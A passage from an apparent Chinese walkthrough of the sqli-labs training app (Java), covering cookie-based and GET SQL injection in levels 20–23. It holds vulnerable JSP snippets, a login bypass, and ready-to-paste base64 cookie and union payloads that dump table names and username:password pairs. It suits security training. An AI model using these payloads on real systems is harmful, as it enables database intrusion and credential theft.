前面关卡的注入点都在参数或 HTTP 头，这关换成 **Cookie**。登录成功后用户名存进 Cookie，再次请求时 `cookie.getValue()` 被直接拼进 SQL。

### （2）漏洞原理

Cookie 的值来自客户端，可以被篡改。代码把 `cookie.getValue()` 直接拼进 SQL，形成注入。

### （3）漏洞产生流程

1. 先用反斜杠绕过 `check_input` 登录，拿到 `uname=Dumb` 的 Cookie；
2. 篡改 Cookie 里的 `uname` 值注入；
3. **实际限制**：Java Servlet 对 Cookie 值里的空格、特殊字符有严格限制，直接塞 union payload 会导致请求被拒（页面跳回登录框）。所以本关的明文 Cookie 注入在 Java 版里很难直接打成。

### （4）Payload

```text
# 第一步：绕过登录拿到 Cookie
POST uname=1\' or 1=1#&passwd=x


# 第二步：篡改 Cookie（明文，Java Servlet 限制多）
Cookie: uname=Dumb' OR '1'='1
Cookie: uname=-1' union select 1,database(),3-- 
→ 含空格/特殊字符的 Cookie 值导致请求异常，页面跳回登录框

# 真正能打的是 Less-21/22 —— 用 base64 编码规避了 Cookie 字符限制。
```

### （5）实测结果（困难）

登录绕过成功（拿到 `uname=Dumb` Cookie），但明文 Cookie 注入因 Servlet 字符限制难以直接生效。

---

## Less-21 Cookie 注入（差异：base64 编码后拼接，单引号）

### （1）源码与漏洞点

```jsp
String encodeName = cookie.getValue();
byte[] decodedBytes = Base64.getDecoder().decode(encodeName);      // ← base64 解码
String decodeName = new String(decodedBytes);
String sql1 = "SELECT * FROM users WHERE username='" + decodeName + "' LIMIT 0,1";   // ← 解码后拼接
```

和 Less-20 的差异：Cookie 值先 base64 解码，再拼进 SQL，闭合符是 `'`。

### （2）漏洞原理

**base64 是编码，不是防护**。编码后的字符串只含字母数字和 `+/=`，完美避开了 Java Servlet 对 Cookie 字符的限制。把 payload 先 base64 编码放进 Cookie，服务端解码后拼进 SQL，注入就成立了。

### （3）漏洞产生流程

1. 构造 SQL payload；
2. 把 payload 做 base64 编码；
3. 编码结果作为 Cookie 的 `uname` 值发送；
4. 服务端解码、拼接、执行，结果回显到页面。

### （4）Payload

```text
# 先把 payload base64 编码（命令行：echo -n "payload" | base64）

# 正常 Cookie
uname=RHVtYg==                                    # base64("Dumb")

Cookie 分支是 `SELECT *`,3 列,页面回显 username / password / id 三处。把数据放在第 2 列(username 位)即可。下面四条 base64 都是实测能用的,直接复制：

```text
# 爆库名
Cookie: uname=LTEnIHVuaW9uIHNlbGVjdCAxLGRhdGFiYXNlKCksMy0tIA==
→ Your Login name: security

# 爆表名
Cookie: uname=LTEnIHVuaW9uIHNlbGVjdCAxLGNvbnZlcnQoZ3JvdXBfY29uY2F0KHRhYmxlX25hbWUpIHVzaW5nIGdiayksMyBmcm9tIGluZm9ybWF0aW9uX3NjaGVtYS50YWJsZXMgd2hlcmUgdGFibGVfc2NoZW1hPWRhdGFiYXNlKCktLSA=
→ emails,referers,uagents,users

# 爆列名
Cookie: uname=LTEnIHVuaW9uIHNlbGVjdCAxLGNvbnZlcnQoZ3JvdXBfY29uY2F0KGNvbHVtbl9uYW1lKSB1c2luZyBnYmspLDMgZnJvbSBpbmZvcm1hdGlvbl9zY2hlbWEuY29sdW1ucyB3aGVyZSB0YWJsZV9zY2hlbWE9ZGF0YWJhc2UoKSBhbmQgdGFibGVfbmFtZT0ndXNlcnMnLS0g
→ id,username,password

# 爆数据（一次全出）
Cookie: uname=LTEnIHVuaW9uIHNlbGVjdCAxLGNvbnZlcnQoZ3JvdXBfY29uY2F0KGNvbmNhdCh1c2VybmFtZSwweDNhLHBhc3N3b3JkKSkgdXNpbmcgZ2JrKSwzIGZyb20gdXNlcnMtLSA=
→ Dumb:x,Angelina:I-kill-you,...admin:test
```

![image-20261202180416275](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261202180416275.png)

![image-20261202180456361](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261202180456361.png)



自己生成别的 payload 时用：

```bash
echo -n "payload" | base64
```

---

## Less-22 Cookie 注入（同 Less-21，差异：闭合从 `'` 变成 `"`）

```jsp
byte[] decodedBytes = Base64.getDecoder().decode(encodeName);
String decodeName = new String(decodedBytes);
String sql1 = "SELECT * FROM users WHERE username=\"" + decodeName + "\" LIMIT 0,1";   // ← 双引号
```

只有闭合符从 `'` 换成 `"` 这一处不同，其余原理、流程同 Less-21，base64 编码绕过 Cookie 字符限制。

### （1）Payload

同 Less-21,只是 payload 里的闭合符换成双引号。四条 base64 都实测可用：

```text
# 爆库名
Cookie: uname=LTEiIHVuaW9uIHNlbGVjdCAxLGRhdGFiYXNlKCksMy0tIA==
→ security

# 爆表名
Cookie: uname=LTEiIHVuaW9uIHNlbGVjdCAxLGNvbnZlcnQoZ3JvdXBfY29uY2F0KHRhYmxlX25hbWUpIHVzaW5nIGdiayksMyBmcm9tIGluZm9ybWF0aW9uX3NjaGVtYS50YWJsZXMgd2hlcmUgdGFibGVfc2NoZW1hPWRhdGFiYXNlKCktLSA=

# 爆列名（注意这关闭合是双引号，表名也要用双引号）
Cookie: uname=LTEiIHVuaW9uIHNlbGVjdCAxLGNvbnZlcnQoZ3JvdXBfY29uY2F0KGNvbHVtbl9uYW1lKSB1c2luZyBnYmspLDMgZnJvbSBpbmZvcm1hdGlvbl9zY2hlbWEuY29sdW1ucyB3aGVyZSB0YWJsZV9zY2hlbWE9ZGF0YWJhc2UoKSBhbmQgdGFibGVfbmFtZT0idXNlcnMiLS0g

# 爆数据（一次全出）
Cookie: uname=LTEiIHVuaW9uIHNlbGVjdCAxLGNvbnZlcnQoZ3JvdXBfY29uY2F0KGNvbmNhdCh1c2VybmFtZSwweDNhLHBhc3N3b3JkKSkgdXNpbmcgZ2JrKSwzIGZyb20gdXNlcnMtLSA=
→ Dumb:x,Angelina:I-kill-you,...admin:test
```

---

## Less-23 过滤注释（同 Less-1，差异：标题说过滤，源码其实没写）

```jsp
//todo  还没写过滤                                    // ← 源码里的 TODO
String id = request.getParameter("id");
String sql ="SELECT * FROM users WHERE id='" + id + "' LIMIT 0,1";
```

标题说“过滤注释”，但源码第 19 行明明白白写着 `//todo 还没写过滤`——**过滤根本没实现**。原理、流程完全同 Less-1，注释符照用。

### （1）Payload

```text
?id=1'
?id=1' order by 4--+
?id=-1' union select 1,database(),3--+
?id=-1' union select 1,convert(group_concat(table_name) using gbk),3 from information_schema.tables where table_schema=database()--+
?id=-1' union select 1,convert(group_concat(column_name) using gbk),3 from information_schema.columns where table_schema=database() and table_name='users'--+
?id=-1' union select 1,convert(group_concat(concat(username,0x3a,password)) using gbk),3 from users--+
```

---

## 全关卡对照表

| 关卡 | 参数位置 | 闭合 | 数据带出 | 防护/特殊点 | 实测能否注入 |
|---|---|---|---|---|---|
| Less-1 | GET id | `'` | union 回显 | 无 | ✅ |
| Less-2 | GET id | 无 | union 回显 | 整型 | ✅ |
| Less-3 | GET id | `')` | union 回显 | 括号变形 | ✅ |
| Less-4 | GET id | `")` | union 回显 | 双引号括号 | ✅ |
| Less-5 | GET id | `'` | 报错注入 | 报错回显 | ✅ |
| Less-6 | GET id | — | — | **源码写错，输入被覆盖** | ❌ |
| Less-7 | GET id | `'))` | union 回显 | 报错写死，注释用 `%23` | ✅ |
| Less-8 | GET id | `'` | union 回显 | 标题盲注，实际可 union | ✅ |
| Less-9 | GET id | `'` | 时间盲注 | 无差异回显 | ✅ |
| Less-10 | GET id | `"` | 时间盲注 | 双引号 | ✅ |
| Less-11 | POST uname | `'` | union 回显 | 两个参数都拼 | ✅ |
| Less-12 | POST uname | `")` | union 回显 | 双引号括号 | ✅ |
| Less-13 | POST uname | `')` | 报错注入 | 回显被注释 | ✅ |
| Less-14 | POST uname | `"` | 报错注入 | 回显被注释 | ✅ |
| Less-15 | POST uname | `'` | 时间盲注 | 回显报错都注释 | ✅ |
| Less-16 | POST uname | `")` | 时间盲注 | 双引号括号 | ✅ |
| Less-17 | POST uname | `'` | 图片判断 | `check_input` 过滤，反斜杠绕过 | ✅ |
| Less-18 | POST + UA 头 | `'` | 图片判断 | `check_input` + INSERT | ⚠️ 不稳定 |
| Less-19 | POST + Referer | `'` | 图片判断 | `check_input` + INSERT | ✅ |
| Less-20 | Cookie 明文 | `'` | 回显 | Servlet 字符限制 | ⚠️ 困难 |
| Less-21 | Cookie base64 | `'` | 回显 | base64 编码 | ✅ |
| Less-22 | Cookie base64 | `"` | 回显 | base64 编码 | ✅ |
| Less-23 | GET id | `'` | union 回显 | 标题过滤，源码未写 | ✅ |

## 从 23 关里提炼出的套路

读到这里，把 23 关连起来看，会发现套路其实很固定：

**第一步，找输入从哪来。** 可能是 GET 参数、POST 表单、HTTP 头、Cookie。位置变了，但都是 `request.getParameter()` / `getHeader()` / `getCookies()` 取来的外部数据。

**第二步，看输入怎么进 SQL。** 23 关全是字符串拼接 `+`，没有一个用 `?` 占位符。底层 `Statement.executeQuery()` 又把拼好的字符串原样执行。这两点凑齐，注入就是必然。

**第三步，找闭合符。** 看 SQL 里变量被什么包着：`'`、`"`、`')`、`")`、(`'`))`。输入对应的闭合符就能逃逸。

**第四步，看结果怎么带出来。** 能回显就用 union；只回显报错就用 `updatexml`；什么都不回显就用 `sleep()` 盲注。数据带出方式变了，但“爆库 → 爆表 → 爆列 → 爆数据”的查询逻辑没变。

**第五步，看有没有过滤。** 有 `check_input` 就想办法绕（反斜杠、编码）；看到 base64 要明白它只是编码不是防护；看到标题说过滤就去源码核实——Less-23 的 `//todo` 就是活例子。

最后记住一句话：**漏洞原理只有一条，变化的是外壳。** 闭合符、参数位置、带出方式、过滤措施，这四样组合起来，就构成了 23 关的全部差异。
